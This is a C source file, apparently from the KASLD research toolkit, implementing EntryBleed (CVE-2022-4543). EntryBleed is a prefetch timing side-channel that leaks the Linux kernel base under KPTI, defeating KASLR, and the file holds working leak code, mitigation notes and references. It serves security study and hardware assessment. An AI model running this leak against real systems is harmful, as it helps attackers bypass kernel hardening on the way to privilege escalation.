// This file is part of KASLD - https://github.com/bcoles/kasld
//
// EntryBleed (CVE-2022-4543) prefetch side-channel address leak.
//
// Recovers the kernel-text base under KPTI by timing prefetch of candidate
// addresses for entry_SYSCALL_64: it sits at a build-specific static offset
// from the base (stable even under FG-KASLR), and the per-build offset table
// below converts the leaked page into the base.
//
// EntryBleed is a KPTI-specific bypass (Intel; AMD never enables KPTI, so it is
// not affected). Under KPTI the user page tables expose only the entry
// trampoline, so entry_SYSCALL_64 stands out as the one leakable kernel page
// and the base is pinned reliably. v6.2 (97e3d26b) randomizes the per-cpu entry
// area to blunt it, but distro versions do not track mainline so there is no
// clean version boundary, and it is won't-fix upstream and by distros.
//
// Without KPTI the whole kernel is user-mapped, so no single page stands out
// and the technique does not apply: the component declines. Recovering a
// KPTI-off base is the job of a general prefetch page-table scan (the mapped
// left edge), which the paper defers to and KASLD ships separately. The
// prefetch channel must also be live: some CPUs neutralise it in microcode (the
// timing goes flat) and a hypervisor can flatten it too.
//
// Per-cpu entry-area randomization (mitigates the KPTI path only) landed in
// ~v6.2 on 2022-12-16:
// https://github.com/torvalds/linux/commit/97e3d26b5e5f371b3ee223d94dd123e6c442ba80
//
// Based on proof of concept code by Will:
// https://www.willsroot.io/2022/12/entrybleed.html
//
// Analyzed and formalized in:
// "EntryBleed: A Universal KASLR Bypass against KPTI on Linux"
// (William Liu, Joseph Ravichandran, Mengjia Yan, HASP 2023)
//
// Leak primitive:
//   Data leaked:      kernel text virtual base (via entry_SYSCALL_64)
//   Kernel subsystem: arch/x86 — CPU prefetch timing side-channel
//   Data structure:   entry_SYSCALL_64 (the KPTI entry trampoline)
//   Address type:     virtual (kernel text, page-aligned)
//   Method:           timing (prefetch side-channel)
//   CVE:              CVE-2022-4543
//   Patched:          v6.2 (97e3d26b); won't-fix upstream and by distros
//   Access check:     N/A (hardware side-channel — no kernel gate)
//   Source:           N/A (hardware side-channel)
//
// Mitigations:
//   v6.2 (97e3d26b) randomizes the per-cpu entry area, blunting the leak. AMD
//   is not affected (it never enables KPTI). Some CPUs neutralise the prefetch
//   channel in microcode (the signal goes flat). Treated as won't-fix upstream
//   and by distros (KASLR is not held to resist local attacks), so there is no
//   reliable per-version boundary; the component probes and self-detects
//   instead.
//
// References:
// https://gruss.cc/files/prefetch.pdf
// https://www.openwall.com/lists/oss-security/2022/12/16/3
// https://www.willsroot.io/2022/12/entrybleed.html
// https://dl.acm.org/doi/pdf/10.1145/3623652.3623669
// https://googleprojectzero.blogspot.com/2022/12/exploiting-CVE-2022-42703-bringing-back-the-stack-attack.html
// https://bugs.chromium.org/p/project-zero/issues/detail?id=2351
//
// Debugging:
//   -v / KASLD_VERBOSE        the CPU/KPTI posture and the recovered base.
//   KASLD_ENTRYBLEED_DEBUG=1  the mean cycle count of every probed slot, for
//                             each offset tried, with the minimum marked. The
//                             winner alone cannot show whether it stood clear
//                             of the noise or merely happened to be lowest.
//
// KASLD_BUILD_NO_OPTIMIZE: built -O0 (Makefile) so the optimizer cannot reorder
// or elide the timing / cache-probe / speculation measurements this technique
// relies on; a per-function no-opt attribute is not a reliable substitute.
// ---
// <bcoles@gmail.com>

#if !defined(__x86_64__) && !defined(__amd64__)
#error "Architecture is not supported"
#endif

#define _GNU_SOURCE
#include "include/entry_text_era.h"
#include "include/kasld/api.h"
#include "include/kasld/cli.h"
#include "include/kasld/hash.h"
#include "include/sidechannel.h"
#include <stdlib.h>
#include <string.h>
#include <sys/utsname.h>
#include <unistd.h>

KASLD_EXPLAIN(
    "EntryBleed (CVE-2022-4543): a KPTI-specific KASLR bypass on x86_64. "
    "Under KPTI the user page tables expose only the entry_SYSCALL_64 "
    "trampoline, so timing prefetch across candidate addresses reveals "
    "that one uniquely-mapped page and pins the base. Without KPTI the "
    "whole kernel is mapped and no page stands out, so the component "
    "declines and leaves KPTI-off bases to a general prefetch scan. v6.2 "
    "randomizes the entry area to blunt it; some CPUs neutralise the "
    "channel in microcode.");

KASLD_META("method:timing\n"
           "phase:probing\n"
           "discloses:virtual\n"
           "source:live\n"
           "cve:CVE-2022-4543\n"
           "patch:v6.2\n"
           "hardware:prefetch side-channel\n");

struct kernel_info {
  uint64_t uname_hash; /* FNV-1a-64 of the trimmed "<release> <version>" */
  uint32_t
      entry_syscall_64; /* page-aligned offset from _text to entry_SYSCALL_64 */
};

/* Per-build entry_SYSCALL_64 offsets keyed on an FNV-1a-64 hash of the full
 * uname "<release> <version>" (same keying as qemu_tcg_iret /
 * bpf_verifier_ksym); the readable uname stays as a trailing // comment.
 *
 * Presence here is NOT an assertion that a listed build is exploitable.
 * EntryBleed is treated as won't-fix by upstream and the major distros (Red
 * Hat: kernel "Affected"; Debian: every suite marked vulnerable, "KASLR is not
 * expected to be resistant to local attacks"). The v6.2 mitigation (97e3d26b,
 * per-cpu entry-area randomization) blunts the leak on >= 6.2, but distro
 * kernel versions do not track mainline (e.g. an Ubuntu 6.8 build is not
 * mainline 6.8, let alone 6.2), so a listed build may be fully vulnerable or
 * effectively patched -- the version alone cannot say. The runtime probe
 * self-detects: where the offset no longer resolves the base no base wins a
 * majority across passes and the component declines, so an over-inclusive row
 * is inert (the entry area was randomized away, the CPU does not expose it, or
 * the channel is microcode-flat). */
// offsets must be page aligned
#ifdef __has_include
#if !__has_include("offsets/entrybleed.inc")
#error "offsets/entrybleed.inc missing — regenerate the offset table"
#endif
#endif
#include "offsets/entrybleed.inc"
#ifndef KASLD_OFFSETS_PRESENT
#error "offsets/entrybleed.inc did not define the table — regenerate it"
#endif
#undef KASLD_OFFSETS_PRESENT

static struct utsname get_kernel_version(void) {
  struct utsname u;
  int rv = kasld_uname(&u);
  if (rv != 0) {
    kasld_err("kasld_uname()");
    exit(KASLD_EXIT_UNAVAILABLE);
  }
  return u;
}

#define ARRAY_SIZE(x) (sizeof(x) / sizeof((x)[0]))
#define KERNEL_VERSION_SIZE_BUFFER 512

static int detect_kernel_version(void) {
  struct utsname u;
  char kernel_version[KERNEL_VERSION_SIZE_BUFFER];

  u = get_kernel_version();

  if (strstr(u.machine, "64") == NULL) {
    kasld_err("system is not using a 64-bit kernel");
    exit(kasld_disp_absent("not a 64-bit kernel"));
  }

  kasld_uname_fingerprint(kernel_version, KERNEL_VERSION_SIZE_BUFFER, &u);
  uint64_t h = kasld_fnv1a64(kernel_version);

  unsigned long i;
  for (i = 0; i < ARRAY_SIZE(offsets); i++) {
    if (offsets[i].uname_hash == h) {
      kasld_info("kernel version '%s' detected", kernel_version);
      return i;
    }
  }

  /* Informational only. The scan runs without a row, so whether this run has
   * anything to report is not settled here; filing a disposition at this point
   * would state "inconclusive" beside a result the caller goes on to emit. */
  kasld_info("kernel version '%s' not recognized; scanning without an offset "
             "row",
             kernel_version);
  return -1;
}

#define STEP 0x100000ul
#define ARR_SIZE                                                               \
  (unsigned long)((VIRT_TEXT_PLAUSIBLE_MAX - VIRT_TEXT_PLAUSIBLE_MIN) / STEP)

/* Passes for the majority vote over leak_syscall_entry(). A vulnerable system
 * agrees on the base across most passes; an odd budget lets a clear majority
 * form while an occasional noisy pass is outvoted rather than failing the
 * probe. */
#define EB_VOTE_PASSES 7

static int debug_mode; /* KASLD_ENTRYBLEED_DEBUG: the whole slot profile */

/* Locate the cheapest slot in a collected profile and convert it by `offset`:
 * the image base where a row supplied one, the located slot itself where it did
 * not, or 0 where the slot is not a plausible kernel-text address.
 *
 * A pure function of the profile, separated from the measurement so the window
 * arithmetic can be exercised directly -- the timing loop cannot be, and an
 * off-by-one slot here is an off-by-STEP error in everything downstream. */
static uint64_t decide_from_profile(const uint64_t *data, uint64_t scan_start,
                                    uint64_t offset) {
  uint64_t min = ~(uint64_t)0, addr = ~(uint64_t)0;
  unsigned long index;

  for (index = 0; index < ARR_SIZE; index++)
    if (data[index] < min) {
      min = data[index];
      addr = scan_start + index * STEP;
    }

  /* The whole profile, not just the winner. The technique picks the cheapest
   * slot, so a wrong answer looks identical to a right one from the winner
   * alone -- what separates them is whether the minimum stands clear of the
   * rest or sits inside the noise, which needs every slot to see. */
  if (debug_mode) {
    kasld_info("# entrybleed offset 0x%lx: mean cycles per slot",
               (unsigned long)offset);
    for (index = 0; index < ARR_SIZE; index++) {
      unsigned long slot = (unsigned long)(scan_start + index * STEP);
      kasld_info("#   0x%lx %lu%s", slot, (unsigned long)data[index],
                 slot == (unsigned long)addr ? "  <- min" : "");
    }
  }

  if (!kasld_addr_is_kernel_text(addr))
    return 0;

  return addr - offset;
}

static uint64_t leak_syscall_entry(uint64_t offset) {
  uint64_t data[ARR_SIZE] = {0};
  uint64_t SCAN_START = VIRT_TEXT_PLAUSIBLE_MIN + offset;

  int iterations = 100;
  int dummy_iterations = 5;
  int i;
  unsigned long idx;
  for (i = 0; i < iterations + dummy_iterations; i++) {
    for (idx = 0; idx < ARR_SIZE; idx++) {
      uint64_t test = SCAN_START + idx * STEP;
      syscall(104);
      uint64_t time = time_prefetch(test);
      if (i >= dummy_iterations)
        data[idx] += time;
    }
  }
  /* Per-slot mean. The decision below is invariant to a uniform scale, but the
   * profile is also what the debug readout prints, and a mean is the figure a
   * reader compares against another machine's. */
  for (idx = 0; idx < ARR_SIZE; idx++)
    data[idx] /= (unsigned)iterations;

  return decide_from_profile(data, SCAN_START, offset);
}

static unsigned long get_kernel_addr_entrybleed(int *tabulated) {
  int cpu = detect_cpu_vendor();

  if (cpu == CPU_VENDOR_UNKNOWN) {
    kasld_err("Unknown CPU vendor");
    exit(kasld_disp_absent("unknown CPU vendor"));
  }

  enum kpti_state kpti = detect_kpti_state();
  const char *kpti_word = kpti == KPTI_ON    ? "enabled"
                          : kpti == KPTI_OFF ? "disabled"
                                             : "in an unestablished state";

  kasld_info("%s CPU with KPTI %s", (cpu == CPU_VENDOR_AMD ? "AMD" : "Intel"),
             kpti_word);

  // EntryBleed is a KPTI-specific bypass: it relies on the entry trampoline
  // being the one kernel page KPTI leaves mapped in the user page tables.
  // Without KPTI the whole kernel is user-mapped, no single page stands out,
  // and the scan locks onto the mapped region's left edge and reports a base an
  // offset too low. Recovering a KPTI-off base is the general prefetch scan's
  // job, so decline rather than emit a systematically wrong base.
  //
  // An unestablished state licenses nothing either: it is not an absence, since
  // nothing showed the entry page is not exposed, and not a confirmed control,
  // since no control was identified. A refused read is the target's policy and
  // a missing file is how it was built, so reporting either as an absence would
  // make this run evidence about the target that it is not.
  switch (kpti) {
  case KPTI_ON:
    break;
  case KPTI_OFF:
    kasld_err("no KPTI: EntryBleed does not apply; the general prefetch scan "
              "recovers KPTI-off bases");
    exit(kasld_disp_absent("no KPTI: EntryBleed's entry-page exposure requires "
                           "KPTI; the general prefetch scan recovers KPTI-off "
                           "bases"));
  case KPTI_UNKNOWN:
    kasld_err("KPTI state not established (%s): EntryBleed's entry-page "
              "exposure requires KPTI, and a state nothing established does "
              "not license the scan",
              cpuinfo_access_phrase());
    exit(kasld_disp_inconclusive(
        "KPTI state not established; EntryBleed requires KPTI"));
  }

  // AMD was never Meltdown-vulnerable and so never enables KPTI; reaching here
  // on AMD is a forced configuration the technique is not known to work on.
  if (cpu == CPU_VENDOR_AMD) {
    kasld_err("AMD with KPTI is not affected by EntryBleed");
    exit(kasld_disp_mitigation("kpti", "AMD with KPTI (not affected)"));
  }

  // Every slot is timed with rdtscp, so without it there is nothing to compare
  // and the scan would read its own uninitialised timer. Only the timer half of
  // the shared prefetch gate applies here: that gate reports KPTI as the
  // control which defeats a scan, where this technique requires KPTI and has
  // already established it above.
  if (!has_rdtscp()) {
    kasld_err("rdtscp instruction not supported on this CPU");
    exit(kasld_disp_absent("no rdtscp: the slot timing this technique "
                           "measures cannot be taken on this CPU"));
  }

  // An untabulated build is the ordinary case on the newest kernels, which a
  // uname-keyed table can never cover. The row converts a located slot into the
  // image base; it is not what finds the slot. Scanning from the window's own
  // floor locates the same absolute address -- the offset only shifts where the
  // sweep starts and is subtracted at the end -- so the scan still runs, and
  // what it yields is an entry-text address rather than a base.
  int kernel = detect_kernel_version();
  uint64_t offset = kernel >= 0 ? offsets[kernel].entry_syscall_64 : 0;

  *tabulated = kernel >= 0;

  // Take the majority base over several passes rather than requiring every pass
  // to agree: a vulnerable system returns the same base on most passes, so an
  // occasional noisy pass is outvoted instead of failing the whole probe. Only
  // an unstable result -- no base wins a majority -- counts as no signal.
  // Hold the measuring thread on one CPU for the whole vote. Each pass compares
  // slot timings against each other, so a migration mid-sweep compares two
  // CPUs' caches and page-walk state and reads as a differential that is not
  // there. The caller's affinity mask is restored before returning on every
  // path, which is why the result is carried out rather than returned inline.
  unsigned long votes[EB_VOTE_PASSES];
  unsigned long found = 0;
  struct cpu_pin pin;
  int npass, i;

  pin_cpu_scoped(&pin);
  for (npass = 0; npass < EB_VOTE_PASSES && !found; npass++) {
    votes[npass] = leak_syscall_entry(offset);
    // Stop as soon as one base holds an unbeatable majority of the budget (the
    // remaining passes cannot overturn it): a clean signal pays only the passes
    // it takes to corroborate, and a lone false cluster never reaches it.
    if (kasld_addr_is_kernel_text(votes[npass])) {
      int agree = 0;
      for (i = 0; i <= npass; i++)
        if (votes[i] == votes[npass])
          agree++;
      if (agree > EB_VOTE_PASSES / 2)
        found = votes[npass];
    }
  }
  unpin_cpu(&pin);
  if (found)
    return found;

  // No slot won a majority: the entry area was randomized away (>= v6.2), the
  // CPU does not expose the entry page, the channel is microcode-flat, or the
  // run was simply too noisy -- indistinguishable here.
  kasld_err("no majority base across passes; not confirmed here");
  kasld_disposition(
      DISP_INCONCLUSIVE, NULL,
      "no majority base under KPTI: patched (>= v6.2 entry-area "
      "randomization), the CPU does not expose the entry page, or "
      "too noisy to confirm");
  return 0;
}

int main(void) {
  if (kasld_skip_live_probe("entrybleed"))
    return 0;

  debug_mode = kasld_env_enabled("KASLD_ENTRYBLEED_DEBUG");
  kasld_info("trying EntryBleed (CVE-2022-4543) ...");

  int tabulated = 0;
  unsigned long addr = get_kernel_addr_entrybleed(&tabulated);
  if (!addr) {
    kasld_err("EntryBleed (CVE-2022-4543): kernel base not recovered");
    return 0;
  }

  if (tabulated) {
    kasld_info("possible kernel base: %lx", addr);
    /* addr is the image base (_text): the row carries the entry stub's distance
     * from it, so subtracting it pins entry_SYSCALL_64 exactly. Emit an
     * image-base pin at REGION_KERNEL_IMAGE (not KERNEL_TEXT, which is read as
     * _stext and offset by the head gap). CONF_TIMING is the weakest pin: a
     * parsed base overrides it, an agreeing one corroborates. */
    kasld_result_base(KASLD_TYPE_VIRT, REGION_KERNEL_IMAGE, addr, NULL,
                      CONF_TIMING);
    return 0;
  }

  /* No row, so addr is the located slot itself: an address INSIDE the entry
   * block and therefore inside .text, at an unknown distance above the image
   * base. That is an interior sample and never a base -- the engine turns it
   * into a sound upper bound, which is the whole of what this run proves. */
  kasld_info("leaked entry-text address: %lx (upper bound on base)", addr);
  kasld_result_sample(KASLD_TYPE_VIRT, REGION_KERNEL_TEXT, addr, NULL,
                      CONF_TIMING);

  /* Where the entry stubs sit at the front of .text the distance is not needed:
   * the block is then within one KASLR slot of the image base, so the floored
   * slot IS _text. Where they sit above the bulk of .text the floor says
   * nothing about the base and nothing is emitted, which is why the rows stay
   * load-bearing for those builds. */
  if (kasld_entry_text_era() == ENTRY_TEXT_ERA_FRONT) {
    unsigned long base = kasld_floor_text_base(addr);
    if (kasld_addr_is_kernel_text(base)) {
      kasld_info("recovered image base: %lx (entry text at the front of .text)",
                 base);
      kasld_result_base(KASLD_TYPE_VIRT, REGION_KERNEL_IMAGE, base, "_text",
                        CONF_TIMING);
    }
  }

  return 0;
}
